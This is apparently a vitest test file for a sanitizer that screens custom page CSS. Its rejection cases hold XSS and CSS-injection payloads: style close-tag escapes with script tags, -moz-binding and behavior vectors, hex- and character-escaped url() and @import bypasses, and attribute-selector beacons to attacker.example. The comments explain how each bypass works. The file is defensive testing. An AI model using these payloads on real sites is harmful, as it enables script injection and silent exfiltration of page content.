// ===========================================
// TESTS: sanitizePageCustomCss
// ===========================================

import { describe, it, expect } from 'vitest';
import { sanitizePageCustomCss, PAGE_CUSTOM_CSS_MAX_LENGTH } from './sanitize-page-css';

describe('sanitizePageCustomCss', () => {
  it('passes through real, multi-rule CSS unchanged (trimmed)', () => {
    const css = '.ocms-hero-feature__heading { font-size: 8vw !important; }\n.ocms-final-cta { background: #000; }';
    expect(sanitizePageCustomCss(`  ${css}  `)).toBe(css);
  });

  it('does not false-positive on a benign class/property that merely contains the word "style"', () => {
    // Proves the regex is anchored to the closing-tag PREFIX ("</style"),
    // not just any occurrence of the word "style" — a real class name like
    // this must not be rejected.
    const css = '.style-override { color: red; } .my-style-thing { display: none; }';
    expect(sanitizePageCustomCss(css)).toBe(css);
  });

  it.each([42, null, undefined, {}, [], true])('a non-string value (%p) is treated as absent', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  it.each(['', '   ', '\n\t  \n'])('an empty or whitespace-only string (%p) is treated as absent (the "off" state)', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  it('accepts a value exactly AT the max length boundary (inclusive, not exclusive)', () => {
    const atBound = 'a'.repeat(PAGE_CUSTOM_CSS_MAX_LENGTH);
    expect(sanitizePageCustomCss(atBound)).toBe(atBound);
  });

  it('rejects a value one character OVER the max length', () => {
    const overBound = 'a'.repeat(PAGE_CUSTOM_CSS_MAX_LENGTH + 1);
    expect(sanitizePageCustomCss(overBound)).toBeUndefined();
  });

  it.each([
    '</style><script>alert(1)</script>',
    '</STYLE><img src=x onerror=alert(1)>',
    '</Style   >',
    'body{color:red}</style',
  ])('rejects a value containing a close-tag-injection sequence (%p), case-insensitively, even without a full ">"', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  it.each([
    '<script>alert(1)</script>',
    '<SCRIPT src="evil.js"></SCRIPT>',
  ])('rejects a value containing a literal script tag (%p)', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  it.each([
    '.x { -moz-binding: url("evil.xml#exploit"); }',
    '.X { -MOZ-BINDING: url(evil.xml); }',
    '.x { behavior: url(evil.htc); }',
    '.x { behavior:url(evil.htc); }',
    '.x { BEHAVIOR : url(evil.htc); }',
  ])('rejects a value using a legacy CSS-based script-execution vector (%p), matching this codebase\'s own email sanitizer precedent', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  // CRITICAL, round-2 finding: CSS backslash-hex escapes decode to their
  // literal characters in every real browser's CSS parser BEFORE the parser
  // ever sees "url(" as such — the round-1 regex fix tested the RAW,
  // still-escaped string and every one of these payloads passed through
  // completely unchanged (empirically confirmed exploitable by independent
  // review, not theoretical). These are the EXACT proof-of-concept payloads
  // that review used — \75\72\6c = "url", \69 = "i" (for @import), \62\65
  // \68\61\76\69\6f\72 = "behavior".
  it.each([
    '.x { background: \\75\\72\\6c(https://attacker.example/beacon.png); }',
    '@\\69mport \\75\\72\\6c("https://attacker.example/evil.css");',
    '.x { \\62\\65\\68\\61\\76\\69\\6f\\72:\\75\\72\\6c(evil.htc); }',
  ])('rejects a hex-escape-obfuscated variant of a blocked vector (%p) — the exact bypass independent review found and confirmed exploitable', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  // CRITICAL, round-3 finding: the CSS escape grammar has a SECOND branch
  // the round-2 fix never implemented — a backslash followed by any
  // NON-hex-digit character decodes to that literal character (not just
  // 1-6 hex digits). `\u`, `\r`, `\l` each individually decode to their own
  // plain letter in every real browser, so `\u\r\l(` decodes to `url(` —
  // independently confirmed exploitable by actually executing the round-2
  // sanitizer against these exact payloads before this fix (they passed
  // through completely unchanged).
  it.each([
    '.x { background: \\u\\r\\l(https://attacker.example/beacon.png); }',
    '@\\i\\m\\p\\o\\r\\t \\u\\r\\l("https://attacker.example/evil.css");',
    '.x { \\b\\e\\h\\a\\v\\i\\o\\r:\\u\\r\\l(evil.htc); }',
  ])('rejects a NON-hex single-character escape obfuscated variant (%p) — the second bypass independent review found and confirmed exploitable', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  it('rejects a MIXED hex + non-hex escape encoding of the same vector — proves both grammar branches are handled in the same pass, not just individually', () => {
    // \75 (hex escape, "u") + \r (non-hex escape, "r") + \6c (hex escape, "l") = "url"
    expect(sanitizePageCustomCss('.x { background: \\75\\r\\6c(https://attacker.example/x); }')).toBeUndefined();
  });

  it('a value that PASSES still renders the ORIGINAL (still-escaped) text, never the decoded copy used internally for detection', () => {
    // A legitimate, benign use of a CSS hex escape (e.g. a smart-quote
    // character in a content: property) must round-trip unchanged — proving
    // decodeCssEscapesForDetection's output is used ONLY to decide safe/
    // unsafe, never substituted into what actually gets rendered.
    const css = '.quote::before { content: "\\201C"; }';
    expect(sanitizePageCustomCss(css)).toBe(css);
  });

  it('a malformed/out-of-range escape sequence fails closed (does not throw) rather than crashing the render pipeline', () => {
    // \FFFFFF is a valid 6-hex-digit match for the escape regex but decodes
    // to a code point outside the valid Unicode range — String.fromCodePoint
    // throws for it. Must not propagate that throw out of a function every
    // page render calls.
    expect(() => sanitizePageCustomCss('.x { content: "\\FFFFFF"; }')).not.toThrow();
  });

  it.each([
    '.x { background: url(https://attacker.example/beacon.png); }',
    'input[value^="a"] { background: url(//attacker.example/?a); }',
    '.x { background: url(data:text/css,body{display:none}); }',
    ".x { background: URL( 'evil.png' ); }",
    '.x{background:url(/relative/also/blocked.png)}',
  ])('rejects a value containing ANY url() occurrence (%p) — blanket-blocked, not just external-http schemes, per this file\'s own header rationale', (value) => {
    // A real, documented technique: CSS attribute-selector rules + url()
    // can beacon page content to an external host with zero JavaScript.
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  it.each([
    '@import url("https://attacker.example/evil.css");',
    "@IMPORT 'https://attacker.example/evil.css';",
  ])('rejects a value containing @import (%p) — loads an external stylesheet', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  it.each([
    '.x { width: expression(alert(1)); }',
    '.x { WIDTH: EXPRESSION( alert(1) ); }',
  ])('rejects a value containing expression() (%p) — dead in modern browsers, blocked anyway matching the email sanitizer precedent', (value) => {
    expect(sanitizePageCustomCss(value)).toBeUndefined();
  });

  it('rejects the WHOLE value when only part of it is dangerous — never partially strips and passes the rest through', () => {
    // Per this file's own stated convention (matching sanitizeCssLength):
    // a sanitizer that surgically removes just the bad substring and keeps
    // the rest is a partial defense a different encoding could slip past.
    const css = '.safe-rule { color: blue; } </style><script>alert(1)</script> .another-safe-rule { color: green; }';
    expect(sanitizePageCustomCss(css)).toBeUndefined();
  });
});

describe('functions that load a bare string like url() does', () => {
  it.each([
    'a{background:image-set("https://x.example/a" 1x)}',
    'a{background:-webkit-image-set("https://x.example/a" 1x)}',
    'a{background:IMAGE-SET ("https://x.example/a" 1x)}',
    'a{background:image("https://x.example/a")}',
    'a{background:cross-fade(10% "https://x.example/a", red)}',
    'a{content:src("https://x.example/a")}',
    'a{background:\\69mage-set("https://x.example/a" 1x)}',
  ])('rejects %s', (css) => {
    expect(sanitizePageCustomCss(css)).toBeUndefined();
  });

  it('still passes properties whose names merely contain the word image', () => {
    const css = 'a{background-image:linear-gradient(red,blue);border-image-slice:3;mask-image:none}';

    expect(sanitizePageCustomCss(css)).toBe(css);
    expect(sanitizePageCustomCss('a{list-style-image:none}')).toBe('a{list-style-image:none}');
  });
});
